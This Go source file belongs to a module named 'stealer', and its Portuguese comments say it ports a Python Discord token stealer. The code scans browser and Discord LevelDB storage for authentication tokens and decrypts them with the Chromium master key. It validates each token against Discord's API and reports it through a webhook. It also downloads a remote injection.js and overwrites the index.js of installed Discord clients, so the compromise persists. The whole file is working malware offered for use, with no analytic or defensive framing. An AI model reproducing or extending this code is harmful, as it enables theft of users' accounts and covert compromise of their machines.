package browser

import (
	"context"
	"encoding/base64"
	"errors"
	"io"
	"io/fs"
	"net/http"
	"os"
	"path/filepath"
	"regexp"
	"strings"

	"stealer/internal/crypto"
	"stealer/internal/obf"
	"stealer/internal/types"
)

const userAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:102.0) Gecko/20100101 Firefox/102.0"

// tokenRes replica os dois regex de getT0k3n (copiados literalmente).
func tokenRes() []*regexp.Regexp {
	return []*regexp.Regexp{
		regexp.MustCompile(obf.TokenRe1),
		regexp.MustCompile(obf.TokenRe2),
	}
}

// discordTokenRe replica o regex de G3tD1sc0rd (copiado literalmente).
func discordTokenRe() *regexp.Regexp {
	return regexp.MustCompile(obf.DiscordTokenRe)
}

// ExtractBrowserTokens porta getT0k3n(path, arg): varre path+arg (dir LevelDB),
// aplica os dois regex por linha, valida com CheckToken, deduplica via
// Collector.MarkToken e reporta via o hook (discord.Report).
func ExtractBrowserTokens(b Browser, c *types.Collector) {
	dir := filepath.Join(b.BasePath, b.LevelDBSubpath)
	res := tokenRes()
	for _, line := range levelDBLines(dir) {
		for _, re := range res {
			for _, tok := range re.FindAllString(line, -1) {
				if CheckToken(context.Background(), tok) && c.MarkToken(tok) {
					c.AddToken(types.Token{Browser: b.Name, Profile: b.ProfileSubpath, Token: tok})
					c.SendReport(tok, dir)
				}
			}
		}
	}
}

// ExtractDiscordTokens porta G3tD1sc0rd(path, arg): varre o LevelDB do próprio
// Discord em dir, casa o regex dQw4w9WgXcQ, base64-decoda o sufixo, decifra com
// a master key (AES-GCM) e, se CheckToken passar, deduplica e reporta.
func ExtractDiscordTokens(dir string, key []byte, c *types.Collector) {
	re := discordTokenRe()
	for _, line := range levelDBLines(dir) {
		for _, tok := range re.FindAllString(line, -1) {
			parts := strings.SplitN(tok, obf.TokenMarker, 2)
			if len(parts) != 2 {
				continue
			}
			raw, err := base64.StdEncoding.DecodeString(parts[1])
			if err != nil {
				continue
			}
			decoded, err := crypto.DecryptChromium(key, raw)
			if err != nil {
				continue
			}
			t := string(decoded)
			if CheckToken(context.Background(), t) && c.MarkToken(t) {
				c.AddToken(types.Token{Browser: "discord", Profile: dir, Token: t})
				c.SendReport(t, dir)
			}
		}
	}
}

// CheckToken porta ch1ckT4k1n: GET discordapp.com/api/v6/users/@me; sucesso
// (2xx) => true; qualquer falha/erro HTTP => false.
func CheckToken(ctx context.Context, tok string) bool {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, obf.DiscordAPIMe, nil)
	if err != nil {
		return false
	}
	req.Header.Set("Authorization", tok)
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("User-Agent", userAgent)

	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		return false
	}
	resp.Body.Close()
	return resp.StatusCode/100 == 2
}

// Inject porta inj_discord(): para cada Discord local, baixa injection.js de
// injectionURL, troca "%WEBHOOK%" por webhook e sobrescreve o index.js de todo
// diretório "discord_desktop_core".
func Inject(ctx context.Context, injectionURL, webhook string) error {
	local := os.Getenv("LOCALAPPDATA")
	if local == "" {
		return errors.New("inject: LOCALAPPDATA vazio")
	}

	content, err := fetchText(ctx, injectionURL)
	if err != nil {
		return err
	}
	content = strings.ReplaceAll(content, "%WEBHOOK%", webhook)

	folders := []string{obf.FolderDiscord, obf.FolderDiscordCanary, obf.FolderDiscordPTB, obf.FolderDiscordDevelopment}
	var errs []error
	for _, name := range folders {
		root := filepath.Join(local, name)
		if st, err := os.Stat(root); err != nil || !st.IsDir() {
			continue
		}
		errs = append(errs, overwriteIndex(root, content))
	}
	return errors.Join(errs...)
}

// overwriteIndex reimplementa o walk em cascata de inj_discord (voidx.py
// L253-275): para cada <LOCALAPPDATA>/<Discord*> existente, exige, em cascata,
// um path com "app-", um dir imediato com "modules" no nome, um path com
// "discord_desktop_core-", um path com "discord_desktop_core" e, por fim, um
// "index.js" nesse diretório — sobrescrevendo-o com content.
func overwriteIndex(root, content string) error {
	var errs []error
	// 1) walk(root): subdirs cujo *path* contenha "app-".
	for _, subdir := range walkDirs(root) {
		if !strings.Contains(subdir, "app-") {
			continue
		}
		// 2) dirs imediatos de subdir cujo *nome* contenha "modules".
		entries, err := os.ReadDir(subdir)
		if err != nil {
			continue
		}
		for _, e := range entries {
			if !e.IsDir() || !strings.Contains(e.Name(), "modules") {
				continue
			}
			// 3) walk(subdir/modules): subdirs cujo *path* contenha
			// "discord_desktop_core-".
			for _, coreDir := range walkDirs(filepath.Join(subdir, e.Name())) {
				if !strings.Contains(coreDir, obf.DesktopCoreDash) {
					continue
				}
				// 4) walk(coreDir): subdirs cujo *path* contenha
				// "discord_desktop_core".
				for _, inner := range walkDirs(coreDir) {
					if !strings.Contains(inner, obf.DesktopCore) {
						continue
					}
					// 5) sobrescreve o index.js presente nesse dir.
					idx := filepath.Join(inner, "index.js")
					if st, err := os.Stat(idx); err != nil || st.IsDir() {
						continue
					}
					if err := os.WriteFile(idx, []byte(content), 0644); err != nil {
						errs = append(errs, err)
					}
				}
			}
		}
	}
	return errors.Join(errs...)
}

// walkDirs devolve todos os diretórios sob root (incluindo o próprio root), na
// ordem em que os.walk os produziria; ignora erros de walk, como o Python segue
// adiante.
func walkDirs(root string) []string {
	var dirs []string
	_ = filepath.WalkDir(root, func(p string, d fs.DirEntry, err error) error {
		if err != nil {
			return nil
		}
		if d.IsDir() {
			dirs = append(dirs, p)
		}
		return nil
	})
	return dirs
}

func fetchText(ctx context.Context, url string) (string, error) {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, url, nil)
	if err != nil {
		return "", err
	}
	req.Header.Set("User-Agent", userAgent)
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()
	b, err := io.ReadAll(resp.Body)
	if err != nil {
		return "", err
	}
	return string(b), nil
}
